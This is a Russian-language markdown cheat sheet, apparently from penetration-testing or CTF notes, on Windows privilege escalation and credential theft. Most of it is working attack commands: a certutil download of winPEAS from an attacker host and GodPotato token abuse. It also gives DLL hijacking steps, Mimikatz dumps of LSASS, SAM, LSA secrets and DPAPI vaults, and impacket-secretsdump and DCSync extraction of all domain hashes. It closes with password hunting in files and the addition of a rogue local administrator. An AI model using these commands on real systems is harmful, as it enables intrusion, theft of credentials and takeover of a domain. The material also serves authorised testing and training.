[← назад](README.md)

# Windows Privilege Escalation

## Автоматический энум
```
certutil -urlcache -split -f http://<attacker-ip>:8000/winPEASx64.exe C:\Users\Public\winPEASx64.exe
```

## Права текущего токена
```
whoami /priv
```
`SeImpersonatePrivilege` включён → потенциал для Potato-family эксплойтов
(JuicyPotato/RoguePotato/GodPotato — в зависимости от версии ОС/.NET).

## GodPotato (локальный privesc через impersonation)
```
put GodPotato-NET4.exe        # через smbclient или evil-winrm upload
.\GodPotato-NET4.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\system.txt"
.\GodPotato-NET4.exe -cmd "cmd /c whoami"
```

## Ручная энумерация домена/локалки с рабочей станции (без BloodHound)
Полезно, когда нет шелла для запуска BloodHound/nxc, но есть
cmd/PowerShell-доступ — все команды нативные, не триггерят AV:
```
whoami /priv                   # см. выше
whoami /groups                 # группы текущего токена
net user                       # локальные пользователи
net user <username> /domain    # инфо о конкретном доменном юзере
net user /domain                # список доменных пользователей
net localgroup administrators   # кто локальный админ на этой машине
net group /domain                # доменные группы
quser                            # кто сейчас залогинен (RDP-сессии) — цели для token impersonation
```

## DLL Hijacking
Если привилегированный процесс (служба/планировщик) ищет DLL по
стандартному порядку поиска Windows и одна из директорий поиска
доступна на запись текущему юзеру — можно подложить вредоносную DLL с
тем же именем, которая выполнится с правами процесса:
1. Найти процесс, запускаемый с повышенными правами, и DLL, которую он
   грузит без абсолютного пути (Process Monitor — фильтр `NAME NOT
   FOUND` по `.dll`, или статический анализ импортов).
2. Проверить права на запись в директории поиска (рабочая директория
   процесса, `PATH`, системные каталоги — в этом порядке).
3. Положить DLL с нужным именем и экспортируемыми функциями-заглушками
   (либо просто `DllMain` с полезной нагрузкой) в первую подходящую по
   правам на запись директорию поиска.
4. Триггернуть перезапуск процесса/службы — полезная нагрузка выполнится
   с правами, от которых запущен процесс.

## Mimikatz — полный разбор по источникам (локальный Administrator/SYSTEM)

| Хранилище | Что содержит | Зачем | Как получить доступ |
|---|---|---|---|
| LSASS memory | NTLM-хэши, Kerberos-тикеты, иногда plaintext | единый вход между сервисами в текущей сессии | дамп памяти `lsass.exe` |
| SAM + SYSTEM hives | хэши локальных аккаунтов | аутентификация локальных логонов (напр. локальный админ) | экспорт веток реестра, расшифровка через boot key |
| LSA Secrets | кэш доменных кредов, сервисные пароли в открытом виде | офлайн-логон, пароли из запланированных задач/RDP | LSARPC named pipe |
| DPAPI Vault | сохранённые пароли приложений (RDP, браузеры, WiFi) | защищённое пользовательское хранилище секретов | через токен юзера/расшифрованный master key |
| NTDS.dit (только DC) | вся доменная БД: юзернеймы, NTLM/Kerberos ключи | доменная аутентификация и репликация | репликация через MS-DRSR, либо офлайн-парсинг файла |

Все команды ниже — из консоли `mimikatz.exe` на машине с достаточными
правами (обычно нужен локальный Administrator; для SYSTEM-уровня
операций — `token::elevate`).

### LSASS memory — креды активных сессий
```
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords
```
`privilege::debug` включает `SeDebugPrivilege`, без него нет доступа к
памяти чужого процесса. `sekurlsa::logonpasswords` выводит все текущие
логон-сессии: юзера, домен, NTLM/SHA1-хэши и, если есть, plaintext-пароль
из памяти. Если доменный юзер давно не логинился на эту машину — его
кредов в LSASS уже не будет (сессия истекла), тогда см. LSA Secrets ниже.

### SAM + SYSTEM — локальные хэши (офлайн, из PowerShell как Administrator)
```powershell
reg save HKLM\SAM C:\Users\Administrator\Desktop\SAM
reg save HKLM\SYSTEM C:\Users\Administrator\Desktop\SYSTEM
```
```
mimikatz # lsadump::sam /sam:"C:\Users\Administrator\Desktop\SAM" /system:"C:\Users\Administrator\Desktop\SYSTEM"
```
Можно и быстрее, одной командой на локальной машине:
```
.\mimikatz.exe "privilege::debug" "lsadump::sam" "exit"
```

### LSA Secrets — кэшированные доменные креды (нужен SYSTEM-токен)
```
mimikatz # privilege::debug
mimikatz # token::elevate
mimikatz # lsadump::cache
```
`token::elevate` крадёт токен SYSTEM (высшая локальная учётка Windows).
`lsadump::cache` читает on-disk LSA-кэш (MSCacheV2) — хэшированные
доменные логон-секреты, сохранённые для офлайн-аутентификации (когда DC
был недоступен в момент логона).

### DPAPI Vault — сохранённые пароли приложений
```
mimikatz # vault::list
mimikatz # vault::cred /export
```
`vault::list` покажет доступные хранилища (обычно Windows Credentials и
Web Credentials — некоторые веб-креды, например сохранённый пароль
Gmail, могут лежать именно в Windows Credentials в зависимости от
версии/приложения). `vault::cred /export` извлекает найденные записи.

### NTDS.dit — вся доменная база (только с DC, или офлайн-копия файла)
```bash
# удалённо, одной командой с валидными доменными админ-кредами
impacket-secretsdump '<domain>/<user>:<password>@<dc-ip>'

# NTLM-хэши всех юзеров через DCSync, без касания файла на диске
impacket-secretsdump '<domain>/<user>:<password>@<dc-ip>' -just-dc-ntlm

# локальный дамп SAM/LSA секретов этой же тулзой (не только NTDS, работает
# и на обычной рабочей станции без прав на DC)
impacket-secretsdump '<domain>/Administrator:<password>@<target>' -output local_dump
```
Эквивалент в mimikatz на самом DC: `lsadump::dcsync /user:<domain>\<user>`
(см. также [AD → lateral movement](../04-active-directory/lateral-movement.md)
про pass-the-hash после получения хэша).

Подробнее про каждый тип хранилища и права, нужные для доступа — таблица
выше; порядок атаки обычно такой: получить любой шелл → проверить
LSASS (быстро, без лишних шагов) → если нужных кредов там нет, поднять
SYSTEM и проверить LSA Secrets/SAM → DPAPI, если на машине есть
сохранённые пароли приложений → NTDS.dit/DCSync, если удалось дотянуться
до прав над DC.

## Поиск креды в истории PowerShell
```
type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```
Часто там остаются креды, использованные ранее в сессии (например для
`runas`/подключения к другому сервису).

## Поиск паролей сервисов
- VNC в реестре — часто plaintext.
- FileZilla Server config:
  `C:\Program Files\FileZilla Server\FileZilla Server.xml` или
  `C:\xampp\FileZilla Server\FileZilla Server.xml` (MD5 или plaintext в
  зависимости от версии).

## Добавление собственного администратора (если уже есть code exec)
```
net user <username> <password> /add
net localgroup administrators <username> /add
```
